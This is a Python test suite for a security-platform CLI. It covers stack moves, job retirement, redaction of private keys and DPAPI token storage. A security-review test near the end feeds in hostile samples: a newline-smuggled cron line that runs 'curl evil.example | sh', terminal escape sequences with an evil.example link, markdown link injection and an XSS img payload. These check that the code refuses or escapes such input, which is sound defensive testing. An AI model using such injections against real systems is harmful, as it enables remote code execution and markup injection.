    with open(m.CFG_PATH, encoding="utf-8") as f:
        cfg = json.load(f)
    check("config.json follows the active stack", (cfg["fqdn"], cfg.get("entity_salt")), (new, "salt-acme"))
    for k in m.STACK_MOVED_FILES:
        p = os.path.join(tmp, k % new)
        check("%s carried" % k, open(p, encoding="utf-8").read() if os.path.exists(p) else None,
              "history:" + k)
        check("%s gone from the old name" % k, os.path.exists(os.path.join(tmp, k % old)), False)
    check("old caches deleted", [k for k in m.STACK_CACHE_FILES if os.path.exists(os.path.join(tmp, k % old))], [])
    check("the pinned job is retired", [j["stack"] for j in m.collection_status()["jobs"]], [])
    check("...its definition deleted", os.path.exists(os.path.join(tmp, "schedule", label + ".xml")), False)
    check("...and the unregister command handed over", out.get("unregister"),
          m._schedule_unregister("windows", label))
    check("no token in the output", "tok-acme" in raw, False)

    # Moving a stack that isn't active leaves config.json alone and uses that stack's own token.
    probed.clear()
    monkeypatch.setattr(m, "_round_trip", lambda fq, k, c, meth, ep, d, h:
                        probed.append(h.get("Authorization")) or (200, "{}", None, None))
    out, _ = move("beta", "beta2.example.com", any_fqdn=True)
    check("an inactive stack moves", (out["moved"], out["active"]), (True, False))
    check("...checked with its own token", probed, ["Bearer tok-beta-2222"])
    with open(m.CFG_PATH, encoding="utf-8") as f:
        check("...and config.json still points at the active stack", json.load(f)["fqdn"], new)


def test_schedule_rm(m, monkeypatch, capsys, tmp_path):
    """Jobs are found from their heartbeats, so an unregistered task read as `stopped` at every
    session start for good. `schedule rm` retires it: history kept, the definition deleted, and
    nothing done to the OS scheduler."""
    tmp = _domain_env(m, monkeypatch, tmp_path)
    _domain_add(m, capsys, "demo", "demo.example.com", "tok-acme-1111")

    def beat(fq, ts, event="finished"):
        with open(os.path.join(tmp, "heartbeat.%s.jsonl" % fq), "a", encoding="utf-8") as f:
            f.write(json.dumps({"event": event, "run": ts, "ok": False, "ts": ts, "stack": fq,
                                "cadence": "daily"}) + "\n")

    beat("demo.example.com", "2026-10-01T10:00:00Z")
    beat("gone.example.com", "2026-10-02T10:00:00Z")
    os.makedirs(os.path.join(tmp, "schedule"))
    only_def = m.SCHEDULE_LABEL_PREFIX + "written.example.com.plist"
    open(os.path.join(tmp, "schedule", only_def), "w").close()
    check("two jobs report before", len(m.collection_status()["jobs"]), 2)

    out = m.schedule_rm(all_jobs=True)
    check("--all retires every job and every written definition",
          sorted(r["stack"] for r in out["retired"]),
          ["demo.example.com", "gone.example.com", "written.example.com"])
    check("...the definition's own scheduler names its unregister command",
          next(r for r in out["retired"] if r["stack"] == "written.example.com")["os"], "macos")
    check("nothing reports afterwards", m.collection_status()["jobs"], [])
    check("...and connect carries no schedule issue", m.schedule_issues(), None)
    check("history is kept", sum(1 for _ in open(os.path.join(tmp, "heartbeat.demo.example.com.jsonl"))), 2)
    again = m.schedule_rm()
    check("a second rm finds nothing for the active stack", again.get("noJob"), ["demo.example.com"])

    beat("demo.example.com", "2026-10-14T10:00:00Z")
    check("a run after retirement brings the job back",
          [j["stack"] for j in m.collection_status()["jobs"]], ["demo.example.com"])


def test_domain_move_routing():
    """The move is persistent configuration, and stack_moved must not send the user through
    onboarding for a token they already have. SKILL.md carries both; nothing else would notice
    either rule being dropped."""
    skill = skill_with("launch.md", "stacks.md")
    for rule in ("| `stack_moved` |",
                 "**H — stack_moved:**",
                 "If the result carries `domainNotice`",
                 "stacks move",
                 "schedule rm",
                 "company.meridian-cyderes.com"):
        check("SKILL.md carries: %s" % rule[:50], rule in skill, True)
    check("SKILL.md's examples no longer teach the retiring domain", "company.lucidum.cloud" in skill, False)


# Upload fields are not encrypt-marked, so the API returns them as plaintext keys (2026-10-07). The
# allow-list keeps the fields out of output; these are the messages that quote them anyway. All key
# material here is made up.
_FAKE_PEM = ("-----BEGIN PRIVATE KEY-----\nFAKEKEYMATERIALline1abcdefghijklmnop\n"
             "FAKEKEYMATERIALline2qrstuvwxyz012345\n-----END PRIVATE KEY-----\n")
_FAKE_RSA = _FAKE_PEM.replace("BEGIN PRIVATE", "BEGIN RSA PRIVATE").replace("END PRIVATE", "END RSA PRIVATE")
_FAKE_SA = json.dumps({"type": "service_account", "project_id": "scrub-proj",
                       "private_key_id": "0123456789abcdef0123",
                       "private_key": _FAKE_PEM, "client_email": "svc-scrub@scrub.example.com"})
PEM_PROFILES = {"connectorProfiles": [
    {"display_name": "Google Cloud", "bridge_name": "gcp", "profile_name": "GcpProd", "group": "Cloud",
     "json_file": _FAKE_SA,
     "services_list": [
         {"service": "gcp_instance", "display_name": "GCP Instance", "status": "FAIL", "activity": True,
          "message": "Permission denied for svc-scrub@scrub.example.com on project scrub-proj"}]},
    {"display_name": "Oracle Cloud", "bridge_name": "oci", "profile_name": "OciProd", "group": "Cloud",
     "oracle_key_file": _FAKE_RSA,
     "services_list": [
         # A whole key quoted in an error, JSON-escaped as it would be inside a dumped payload.
         {"service": "oci_instance", "display_name": "OCI Instance", "status": "FAIL", "activity": True,
          "message": "could not load key %s" % json.dumps(_FAKE_RSA)},
         # Cut before the END line, as a capped platform message would be.
         {"service": "oci_bucket", "display_name": "OCI Bucket", "status": "FAIL", "activity": True,
          "message": "bad key: " + _FAKE_PEM[:70]}]},
]}
PEM_RUNS = {"content": [
    {"bridge_name": "oci_instance", "platform": "api", "profile": "OciProd", "status": "Error",
     "output_records": 0, "_utc": "2026-10-07T10:00:00.000+00:00", "_time": 1791367200,
     "event_messages": [{"ERROR": "parse failed: private_key=FAKEKEYMATERIALline1abcdefghijklmnop"}]},
]}


def test_private_key_scrub(m, monkeypatch):
    """A private key never survives into connector output, by its own shape and by the key names
    inside a JSON document stored as a string -- `json_file`'s name says nothing about its contents."""
    def fake_call(method, endpoint, body=None, retries=1):
        if "connector/profile" in endpoint:
            return PEM_PROFILES
        if "metrics/connector" in endpoint:
            return PEM_RUNS
        raise AssertionError("unexpected endpoint %r" % endpoint)

    monkeypatch.setattr(m, "call", fake_call)
    blob = json.dumps(m.summarize_connectors()) + json.dumps(m.summarize_connectors(brief=False))
    for leak in ("FAKEKEYMATERIAL", "line2qrstuvwxyz", "svc-scrub", "scrub.example.com"):
        check("scrubbed from connector output: %r" % leak, leak in blob, False)
    check("...leaving a marker and the diagnostic text", "[redacted]" in blob and
          "Permission denied for" in blob and "could not load key" in blob, True)

    # The shape pattern on its own, with no profile values to lean on.
    s = m._scrub
    for label, text in (("PKCS#8", _FAKE_PEM), ("RSA", _FAKE_RSA), ("JSON-escaped", json.dumps(_FAKE_RSA)),
                        ("truncated", _FAKE_PEM[:70]),
                        ("encrypted", _FAKE_PEM.replace("BEGIN PRIVATE", "BEGIN ENCRYPTED PRIVATE")
                         .replace("END PRIVATE", "END ENCRYPTED PRIVATE")),
                        ("OpenSSH", _FAKE_PEM.replace("BEGIN PRIVATE", "BEGIN OPENSSH PRIVATE")
                         .replace("END PRIVATE", "END OPENSSH PRIVATE"))):
        check("%s key body removed by shape" % label, "FAKEKEYMATERIAL" in s("err: " + text + " tail"),
              False)
    two = s("a %s b %s c" % (_FAKE_PEM, _FAKE_RSA))
    check("two keys in one message: the text between them survives", " b " in two, True)
    check("a certificate is not a private key and is left alone",
          "CERTDATA" in s("-----BEGIN CERTIFICATE-----\nCERTDATA\n-----END CERTIFICATE-----"), True)
    check("private_key=value is a credential name too",
          "abc123secret" in s("private_key=abc123secret"), False)
    check("a non-JSON string starting with { is still collected as a plain value",
          m._profile_secrets({"token": "{not json"}), {"{not json"})


def _token_sandbox(m, monkeypatch, tmp_path):
    """A temp ~/.meridian with protected writes ON and no MERIDIAN_* env, for the token tests."""
    tmp = tempfile.mkdtemp(dir=tmp_path)
    monkeypatch.setattr(m, "CFG_DIR", tmp)
    monkeypatch.setattr(m, "CFG_PATH", os.path.join(tmp, "config.json"))
    monkeypatch.setattr(m, "STACKS_PATH", os.path.join(tmp, "stacks.json"))
    monkeypatch.setattr(m, "_CFG_CACHE", None)
    monkeypatch.setattr(m, "_PROTECT_WRITES", None)
    for v in ("MERIDIAN_FQDN", "MERIDIAN_API_TOKEN", "MERIDIAN_ACTION_TOKEN"):
        monkeypatch.delenv(v, raising=False)
    return tmp


class _FakeDpapi:
    """Stands in for DPAPI: reversible, refuses anything it didn't make, and counts decrypts."""
    def __init__(self, scheme, lie=False, fail=False):
        self.scheme, self.lie, self.fail, self.decrypts = scheme, lie, fail, 0

    def protect(self, b):
        if self.fail:
            raise OSError("simulated DPAPI failure")
        return b"FAKE:" + b[::-1]

    def unprotect(self, b):
        self.decrypts += 1
        if not b.startswith(b"FAKE:"):
            raise OSError("not a blob this key made")
        return b"wrong" if self.lie else b[5:][::-1]

    def tuple(self):
        return (self.scheme, self.protect, self.unprotect)


def _add_stack(m, capsys, name, fqdn, token, action=None):
    class A:
        pass
    A.name, A.fqdn, A.token, A.action_token = name, fqdn, token, action
    m.cmd_stacks_add(A())
    return json.loads(capsys.readouterr().out)


def _raw(path):
    with open(path, "rb") as f:
        return f.read()


def test_token_storage(m, monkeypatch, capsys, tmp_path):
    """design/token-encryption.md, phase 1: tokens are protected on every write, readers decrypt
    only at the point of use, and an undecryptable token is token_unreadable, never not_configured.
    A fake protector stands in for DPAPI; test_token_dpapi_real runs the real one on Windows."""
    _token_sandbox(m, monkeypatch, tmp_path)
    fake = _FakeDpapi(m.DPAPI_SCHEME)
    monkeypatch.setattr(m, "_TOKEN_PROTECTOR", fake.tuple())

    # --- every write path protects -----------------------------------------------------------------
    out = _add_stack(m, capsys, "alpha", "alpha.example.com", "tok-alpha-secret-1111", action="act-alpha-9999")
    check("stacks add reports the token as protected", out.get("tokenStorage"), "dpapi")
    for path in (m.STACKS_PATH, m.CFG_PATH):
        raw = _raw(path)
        check("%s holds no plaintext token" % os.path.basename(path), b"tok-alpha" in raw, False)
        check("%s holds no plaintext action token" % os.path.basename(path), b"act-alpha" in raw, False)
    cfg = json.loads(_raw(m.CFG_PATH))
    reg = m.load_stacks()
    check("config.json carries the registry's protected value, not a second encryption",
          cfg.get("api_token_protected"), reg["stacks"]["alpha"].get("api_token_protected"))
    check("...and no plaintext key at all", "api_token" in cfg or "action_token" in cfg, False)

    # --- reading the fqdn decrypts nothing; a request decrypts at the point of use ------------------
    fake.decrypts = 0
    fqdn, api, action = m.load_config()
    m._snapshots_path()
    check("load_config hands back the stored form", isinstance(api, dict), True)
    check("...and offline paths never decrypt", fake.decrypts, 0)
    sent = []
    monkeypatch.setattr(m, "pace", lambda: None)
    monkeypatch.setattr(m, "_ssl_context", lambda: None)
    monkeypatch.setattr(m, "_round_trip", lambda fq, k, c, meth, ep, data, headers:
                        (sent.append(headers["Authorization"]), (200, '{"ok": 1}', None, None))[1])
    check("call() works with a protected token", m.call("GET", "/CMDB/v2/x"), {"ok": 1})
    check("...sending the decrypted token", sent[-1], "Bearer tok-alpha-secret-1111")
    m.call("GET", "/CMDB/v2/data/ldg/x")
    check("...and the action token for LDG", sent[-1], "Bearer act-alpha-9999")

    # --- stacks list: last 4 from the decrypted token, storage reported, nothing else leaks ----------
    m.cmd_stacks_list(None)
    raw_out = capsys.readouterr().out
    row = json.loads(raw_out)["stacks"][0]
    check("stacks list shows the last 4", row["tokenLast4"], "1111")
    check("...and where the token lives", row["tokenStorage"], "dpapi")
    check("...and never the token", "tok-alpha" in raw_out or "FAKE:" in raw_out, False)

    # --- plaintext beside protected: plaintext wins, then gets protected -----------------------------
    cfg = json.loads(_raw(m.CFG_PATH))
    cfg["api_token"] = "tok-rotated-by-old-version"   # what an older install writes after a rotation
    m._private_write(m.CFG_PATH, cfg)
    monkeypatch.setattr(m, "_CFG_CACHE", None)
    check("plaintext wins over a protected value", m.load_config()[1], "tok-rotated-by-old-version")
    mig = m.migrate_tokens()
    check("...and the next migration protects it", mig, {"protected": 1, "problem": None})
    cfg = json.loads(_raw(m.CFG_PATH))
    check("...replacing the stale protected value",
          m.reveal_token(cfg["api_token_protected"]), "tok-rotated-by-old-version")
    check("...with no plaintext left", "api_token" in cfg, False)

    # --- token_unreadable: never not_configured, never sent ------------------------------------------
    cfg["api_token_protected"] = {"scheme": m.DPAPI_SCHEME, "data": "Tk9UQUJMT0I="}   # "NOTABLOB"
    m._private_write(m.CFG_PATH, cfg)
    monkeypatch.setattr(m, "_CFG_CACHE", None)
    called = []
    monkeypatch.setattr(m, "_round_trip", lambda *a: called.append(a) or (200, "{}", None, None))
    diag = m.diagnose_connection()
    check("an undecryptable token is token_unreadable", diag["state"], "token_unreadable")
    check("...not not_configured", diag["state"] == "not_configured", False)
    check("...says a token IS saved and how to replace it",
          "IS saved" in diag["hint"] and "stacks add" in diag["hint"], True)
    check("...and makes no request", called, [])
    try:
        m.call("GET", "/CMDB/v2/x")
        check("call() refuses an undecryptable token", False, True)
    except m.TokenUnreadable as e:
        check("call()'s error classifies as token_unreadable", m.classify_connect_error(str(e)),
              ("token_unreadable", None))
    check("...still without a request", called, [])
    # A value naming another scheme is never handed to this protector, even if its bytes would
    # decrypt: a phase-2 keychain reference is not a DPAPI blob.
    good = json.loads(_raw(m.STACKS_PATH))["stacks"]["alpha"]["api_token_protected"]
    try:
        m.reveal_token({"scheme": "keychain-v1", "data": good["data"]})
        check("another scheme's value is refused", False, True)
    except m.TokenUnreadable as e:
        check("another scheme's value is refused, naming it", "keychain-v1" in str(e), True)
    # Saved on Windows, read where there is no DPAPI (a copied ~/.meridian): the same state.
    monkeypatch.setattr(m, "_TOKEN_PROTECTOR", False)
    cfg["api_token_protected"] = json.loads(_raw(m.STACKS_PATH))["stacks"]["alpha"]["api_token_protected"]
    m._private_write(m.CFG_PATH, cfg)
    check("a protected token on a machine without DPAPI is token_unreadable",
          m.diagnose_connection()["state"], "token_unreadable")
    monkeypatch.setattr(m, "_TOKEN_PROTECTOR", fake.tuple())

    # --- stacks rm sees through the protection ------------------------------------------------------
    _add_stack(m, capsys, "beta", "beta.example.com", "tok-beta-secret-2222")
    reg = m.load_stacks()
    reg["active"] = "alpha"
    m.save_stacks(reg)
    m.mirror_active_to_config(reg)

    class R:
        name, purge = "alpha", False
    m.cmd_stacks_rm(R())
    out = json.loads(capsys.readouterr().out)
    check("rm recognises the protected token config.json holds", out["config"], "switched")
    check("...and config.json now decrypts to the remaining stack",
          m.reveal_token(m.stored_token(json.loads(_raw(m.CFG_PATH)), "api_token")), "tok-beta-secret-2222")
    R.name = "beta"
    m.cmd_stacks_rm(R())
    out = json.loads(capsys.readouterr().out)
    cfg = json.loads(_raw(m.CFG_PATH))
    check("removing the last stack clears the protected keys too",
          (out["config"], [k for k in cfg if "token" in k]), ("cleared", []))


def test_token_migration_on_connect(m, monkeypatch, capsys, tmp_path):
    """Decision 4: connect protects plaintext tokens already on disk, verifies each before dropping
    the plaintext, rewrites nothing once migrated, and never fails because protection did."""
    _token_sandbox(m, monkeypatch, tmp_path)
    monkeypatch.setattr(m, "diagnose_connection", lambda: {"state": "connected"})
    monkeypatch.setattr(m, "ldg_rebuild", lambda: {})
    monkeypatch.setattr(m, "attach_currency", lambda out, *a, **k: out)
    monkeypatch.setattr(m, "data_currency", lambda *a, **k: {})
    monkeypatch.setattr(m, "_attach_schedule_issues", lambda out: out)

    def connect():
        m.cmd_connect(argparse.Namespace(with_connectors=False))
        return json.loads(capsys.readouterr().out)

    def seed_plaintext():
        monkeypatch.setattr(m, "_PROTECT_WRITES", False)   # what an older version left on disk
        _add_stack(m, capsys, "one", "one.example.com", "tok-one-plain-3333")
        _add_stack(m, capsys, "two", "two.example.com", "tok-two-plain-4444")
        monkeypatch.setattr(m, "_PROTECT_WRITES", None)

    fake = _FakeDpapi(m.DPAPI_SCHEME)
    monkeypatch.setattr(m, "_TOKEN_PROTECTOR", fake.tuple())
    seed_plaintext()
    check("seeded files are plaintext", b"tok-one-plain" in _raw(m.STACKS_PATH), True)
    out = connect()
    check("connect protects every plaintext token (two stacks + config.json's copy)",
          out.get("tokensProtected"), 3)
    for path in (m.STACKS_PATH, m.CFG_PATH):
        check("...leaving none in %s" % os.path.basename(path), b"-plain-" in _raw(path), False)
    before = (_raw(m.STACKS_PATH), _raw(m.CFG_PATH))
    stamps = [os.stat(p).st_mtime_ns for p in (m.STACKS_PATH, m.CFG_PATH)]
    time.sleep(0.05)   # so a rewrite would show in the timestamps, not just (identical) bytes
    out = connect()
    check("the next connect says nothing", "tokensProtected" in out, False)
    check("...and rewrites nothing", (_raw(m.STACKS_PATH), _raw(m.CFG_PATH)), before)
    check("...not even with identical bytes",
          [os.stat(p).st_mtime_ns for p in (m.STACKS_PATH, m.CFG_PATH)], stamps)

    # A blob that doesn't decrypt back must never replace the only copy.
    for label, bad in (("decrypts to something else", _FakeDpapi(m.DPAPI_SCHEME, lie=True)),
                       ("encryption fails", _FakeDpapi(m.DPAPI_SCHEME, fail=True))):
        _token_sandbox(m, monkeypatch, tmp_path)
        monkeypatch.setattr(m, "_TOKEN_PROTECTOR", bad.tuple())
        seed_plaintext()
        out = connect()
        check("%s: connect still succeeds" % label, out.get("state"), "connected")
        check("%s: the plaintext is kept" % label, b"tok-one-plain" in _raw(m.STACKS_PATH), True)
        check("%s: and it says so" % label, "left unencrypted" in out.get("tokenStorageNote", ""), True)
        check("%s: nothing claims protection" % label, "tokensProtected" in out, False)

    # No protector (macOS and Linux in phase 1): nothing moves, the file is reported as it is.
    _token_sandbox(m, monkeypatch, tmp_path)
    monkeypatch.setattr(m, "_TOKEN_PROTECTOR", False)
    seed_plaintext()
    before = _raw(m.STACKS_PATH)
    out = connect()
    check("without a protector connect migrates nothing", ("tokensProtected" in out, _raw(m.STACKS_PATH)),
          (False, before))
    out = _add_stack(m, capsys, "three", "three.example.com", "tok-three-5555")
    check("...and stacks add reports the file", out.get("tokenStorage"), "file")


@pytest.mark.skipif(os.name != "nt", reason="real DPAPI exists only on Windows")
def test_token_dpapi_real(m, monkeypatch, capsys, tmp_path):
    """The real CryptProtectData/CryptUnprotectData path, end to end in a temp ~/.meridian."""
    _token_sandbox(m, monkeypatch, tmp_path)
    monkeypatch.setattr(m, "_TOKEN_PROTECTOR", None)   # this platform's own: DPAPI
    blob = m._dpapi(b"dummy-not-a-token", False)
    check("DPAPI round-trips", m._dpapi(blob, True), b"dummy-not-a-token")
    tampered = blob[:-1] + bytes([blob[-1] ^ 1])
    try:
        m._dpapi(tampered, True)
        check("a tampered blob is refused", False, True)
    except OSError:
        check("a tampered blob is refused", True, True)
    out = _add_stack(m, capsys, "real", "real.example.com", "tok-real-dpapi-7777")
    check("stacks add protects with DPAPI", out.get("tokenStorage"), "dpapi")
    check("no plaintext on disk", b"tok-real-dpapi" in _raw(m.STACKS_PATH) + _raw(m.CFG_PATH), False)
    check("and it decrypts back", m.reveal_token(m.load_config()[1]), "tok-real-dpapi-7777")


def test_token_routing(m):
    """SKILL.md is what makes the model handle token_unreadable and say where a token is saved; no
    behaviour test notices one of these rules being dropped."""
    skill = skill_with("launch.md")
    for rule in ("| `token_unreadable` |",
                 "**G — token_unreadable:**",
                 "it was never sent",
                 "on Windows it's encrypted to your Windows account",
                 "If the result carries `tokensProtected`",
                 "If it carries `tokenStorageNote`"):
        check("SKILL.md carries: %s" % rule[:50], rule in skill, True)
    check("SKILL.md no longer calls every saved token plain text",
          "note it's **plain text** in your user profile" in skill, False)


def test_review_2026_10_19(m, monkeypatch, tmp_path):
    """The 2026-10-19 performance and output-security review, each item asserted against the old code.

    P1  call() slept 2s after the last attempt too, so every failing call paid for a retry it never made;
    P3  list/top/summary held every raw page until parallel() returned, then projected;
    P4  connector runs were message-built and scrubbed for every row, and repeats scrubbed once each;
    S5  a newline in --entities added a line to the definition `schedule show` emits;
    S6  the print-to-PDF URL was not percent-encoded, and Chrome ran in its default profile;
    S7  terminal and markdown output printed customer strings raw;
    S8  Slack rendered rule names as mrkdwn and unfurled links;
    S10 _esc left quotes alone, which the report's single-quoted attributes need escaped.
    """
    import argparse as _ap

    # --- P1: no sleep once no attempt remains -----------------------------------------------------
    monkeypatch.setattr(m, "load_config", lambda: ("stack.example", "tok", None))
    monkeypatch.setattr(m, "pace", lambda: None)
    monkeypatch.setattr(m, "_ssl_context", lambda: None)
    slept = []
    with monkeypatch.context() as mp:
        mp.setattr(m.time, "sleep", lambda s: slept.append(s))

        def down(*a):
            raise OSError("getaddrinfo failed")
        mp.setattr(m, "_round_trip", down)
        for retries, want in ((0, []), (1, [2]), (2, [2, 2])):
            slept.clear()
            with pytest.raises(RuntimeError):
                m.call("GET", "/CMDB/v2/x", retries=retries)
            check("transport failure, retries=%d: sleeps only between attempts" % retries, slept, want)
        mp.setattr(m, "_round_trip", lambda *a: (500, "boom", None, None))
        slept.clear()
        with pytest.raises(RuntimeError):
            m.call("GET", "/CMDB/v2/x", retries=1)
        check("HTTP 500, retries=1: one sleep, not two", slept, [2])

    # --- P3: each parallel task returns a projected page ------------------------------------------
    junk = "x" * 64

    def page(n, start=0):
        return [{"Asset_Name": "A%d" % (start + i), "Risk_Score": float(1000 - start - i), "OS": "Linux",
                 "Risk_Level": "3-high", "Junk_Field": junk} for i in range(n)]

    seen = []
    real_parallel = m.parallel

    def spy(tasks):
        out = real_parallel(tasks)
        seen.extend(out)
        return out
    monkeypatch.setattr(m, "parallel", spy)
    monkeypatch.setattr(m, "check_fields", lambda *a, **k: None)

    def raw_records(results):
        """Any task result still carrying a field nobody asked for."""
        found = 0
        for r in results:
            rows = r if isinstance(r, list) else []
            found += sum(1 for x in rows if isinstance(x, dict) and "Junk_Field" in x)
        return found

    monkeypatch.setattr(m, "count_records", lambda *a, **k: 250)
    monkeypatch.setattr(m, "call", lambda meth, ep, body=None, retries=1: {
        "totalRecords": 250, "data": page(100, 100 * body["paging"]["page"])})
    a = _ap.Namespace(table="asset", where=None, select=None, all=False, limit=250, count_only=False)
    out = m.list_records(a)
    check("list still returns every requested row", (out["shown"], out["rows"][0]["Asset_Name"]), (250, "A0"))
    check("...and no list tail task returned a raw record", raw_records(seen), 0)
    check("...nor does a row carry the unselected field", any("Junk_Field" in r for r in out["rows"]), False)

    seen.clear()
    monkeypatch.setattr(m, "_top_rung_start", lambda *a: 0)
    monkeypatch.setattr(m, "_top_rung_save", lambda *a: None)
    out = m.top_n("asset", "Risk_Score", 5)
    check("top still ranks the tail", [r["Asset_Name"] for r in out["top"]], ["A0", "A1", "A2", "A3", "A4"])
    check("...and no top tail task returned a raw record", raw_records(seen), 0)

    seen.clear()
    monkeypatch.setattr(m, "field_type", lambda *a: "String")
    monkeypatch.setattr(m, "call", lambda meth, ep, body=None, retries=1: {
        "totalRecords": 1000, "data": [dict(r, OS="OS%d" % (body["paging"]["page"] % 3))
                                       for r in page(100, 100 * body["paging"]["page"])]})
    monkeypatch.setattr(m, "count_records", lambda t, q: 1000 if not any(
        c.get("searchFieldName") == "OS" and c.get("operator") == "==" for grp in q for c in grp) else 333)
    _sample_only(m, monkeypatch)     # this pins the sample path's pages; the rounds have their own test
    out = m.summarize_by("asset", "OS", refresh=True)
    check("summary still discovers every sampled value", sorted(g["value"] for g in out["groups"]),
          ["OS0", "OS1", "OS2"])
    check("...from the whole sample", out["sampledForValues"], 800)
    # Page 0 used to come back raw, because its totalRecords sized the sample. A count does that now,
    # so page 0 is one of the sampled pages and is reduced inside its task like the rest.
    check("...and no page came back from its task as a raw page",
          sum(1 for r in seen if isinstance(r, dict) and "data" in r), 0)
    monkeypatch.setattr(m, "parallel", real_parallel)

    # --- P4: identical messages, with the scrub paid once per distinct line -----------------------
    secret = "svc-ingest-account"
    lines = [{"WARNING": "2026-08-26 04:26:19 | WARNING  | loguru._logger:warning:1979 - login %s refused" % secret}
             ] * 40 + [{"ERROR": "2026-08-26 04:26:20 | ERROR  | x.y:z:1 - login %s refused" % secret.upper()},
                       {"ERROR": "timeout"}]
    calls = []
    real_scrub = m._scrub
    with monkeypatch.context() as mp:
        mp.setattr(m, "_scrub", lambda t, s=(): (calls.append(t), real_scrub(t, s))[1])
        msg = m._friendly_event_message(lines, limit=3, secrets={secret})
    check("repeats and redaction-equal lines still collapse into one message",
          msg, "login %s refused; timeout" % m.REDACTED)
    check("...and each distinct raw line is scrubbed once", len(calls), 3)

    rows = [{"platform": "crowdstrike", "bridge_name": "cs", "profile": "p", "_time": t, "status": "Success",
             "output_records": t, "_utc": "u%d" % t, "event_messages": [{"INFO": "run %d" % t}]}
            for t in (5, 9, 7)]
    rows.append({"platform": "action", "bridge_name": "act", "profile": "p", "_time": 3, "status": "Success",
                 "event_messages": "acted"})
    built = []
    real_fem = m._friendly_event_message
    with monkeypatch.context() as mp:
        mp.setattr(m, "call", lambda *a, **k: {"content": rows, "totalPages": 1})
        mp.setattr(m, "_friendly_event_message", lambda *a, **k: (built.append(a[0]), real_fem(*a, **k))[1])
        ingest, actions, pipeline, truncated = m._fetch_connector_runs()
    check("the newest run per key still wins", (ingest[("cs", "p")]["records"], ingest[("cs", "p")]["message"]),
          (9, "run 9"))
    check("...an action row is still counted apart", [r["message"] for r in actions], ["acted"])
    check("...and only the winners had a message built", len(built), 2)

    # --- S5: no control character can reach a schedule definition --------------------------------
    # Mocked first, so the label case is refused for its newline and not for an unknown label.
    monkeypatch.setattr(m, "find_label", lambda term: [{"name": "Crown Jewels", "field": "SL_Crown_Jewels",
                                                         "type": "Binary", "table": "asset"}])
    for bad in ("top5:asset:Risk_Score\n* * * * * curl evil.example | sh", "top5:asset\n:Risk_Score",
                "top5:asset:Risk_Score\r", "top5:as set:Risk_Score", "top5:asset:Risk-Score",
                "label:Crown\nJewels:Risk_Score"):
        spec, problem = m.parse_entity_scope(bad)
        check("scope %r is refused" % bad, (spec, bool(problem)), (None, True))
    check("a plain top-N scope still parses", m.parse_entity_scope("top5:asset:Risk_Score")[0]["n"], 5)
    check("...and a label name with a space still parses",
          m.parse_entity_scope("label:Crown Jewels:Risk_Score")[0]["label"], "Crown Jewels")

    # --- S6: the PDF URL is encoded, and Chrome gets a throwaway profile ---------------------------
    ran = []
    import subprocess as _sp
    monkeypatch.setattr(_sp, "run", lambda cmd, **k: ran.append(list(cmd)))
    d = tmp_path / "rep #1"   # '?' would be the other case, but Windows refuses it in a filename
    d.mkdir()
    m._print_to_pdf("chrome", str(d / "r.tmp.html"), str(d / "r.pdf"))
    cmd = ran[0]
    url = cmd[-1]
    check("a '#' or space in the path is percent-encoded", ("%23" in url, "%20" in url, "#" in url),
          (True, True, False))
    check("...and the URL is a file URI", url.startswith("file:///"), True)
    prof = [c.split("=", 1)[1] for c in cmd if c.startswith("--user-data-dir=")]
    check("Chrome runs with a throwaway profile and no extensions",
          (len(prof), "--disable-extensions" in cmd), (1, True))
    check("...which is removed afterwards", bool(prof) and os.path.exists(prof[0]), False)

    # --- S7: terminal and markdown output ---------------------------------------------------------
    esc = "\x1b]8;;https://evil.example\x07click\x1b]8;;\x07 \x9b2J"
    ascii_view = m._ascii_blast_radius({"type": "user", "identity": {"displayName": "Ada" + esc},
                                        "risk": {"score": 50, "level": "3-high"}})
    check("blast radius strips C0/C1 controls", any(c in ascii_view for c in "\x1b\x07\x9b"), False)
    check("...but keeps its line breaks", ascii_view.count("\n") > 3, True)
    v = {"firing": [{"rule": "r|1 [x](https://evil.example)", "message": "a|b\nc\x1b[31m"}], "clear": [],
         "unevaluable": [], "summary": {"firing": 1, "unevaluable": 0, "clear": 0}, "note": "n\x1b[2Jote"}
    md = m.render_alerts(v)
    row = [ln for ln in md.split("\n") if ln.startswith("| \U0001f534")][0]
    check("a pipe in a rule or message cannot split the row", len(re.findall(r"(?<!\\)\|", row)), 4)
    check("...a link cannot form", "](https" in row.replace("\\](", ""), False)
    check("...and no control character survives", "\x1b" in md, False)

    # --- S8: Slack ---------------------------------------------------------------------------------
    sl = m.render_alerts_slack({"firing": [{"rule": "*bold* `tick` ~s~", "message": "m"}], "clear": [],
                                "unevaluable": [], "summary": {"firing": 1, "unevaluable": 0, "clear": 0}})
    check("a Slack rule name is a code span the name cannot close", "`*bold* 'tick' ~s~`" in sl["text"], True)

    # --- S10: quotes ---------------------------------------------------------------------------------
    check("_esc escapes both quote characters", m._esc("a'b\"c<&"), "a&#x27;b&quot;c&lt;&amp;")
    _, _, body = m._profile_html({"type": "user", "identity": {"ownerName": "U"},
                                  "risk": {"score": 1, "level": "1-low"},
                                  "threats": {"leakedCredentialCount": "<img src=x onerror=alert(1)>"}})
    check("a non-numeric leaked-credential count cannot inject markup", "<img" in body, False)

    # Last, because it names a helper the old code doesn't have.
    check("_md_cell escapes a backslash before what it protects", m._md_cell("a\\|b"), "a\\\\\\|b")
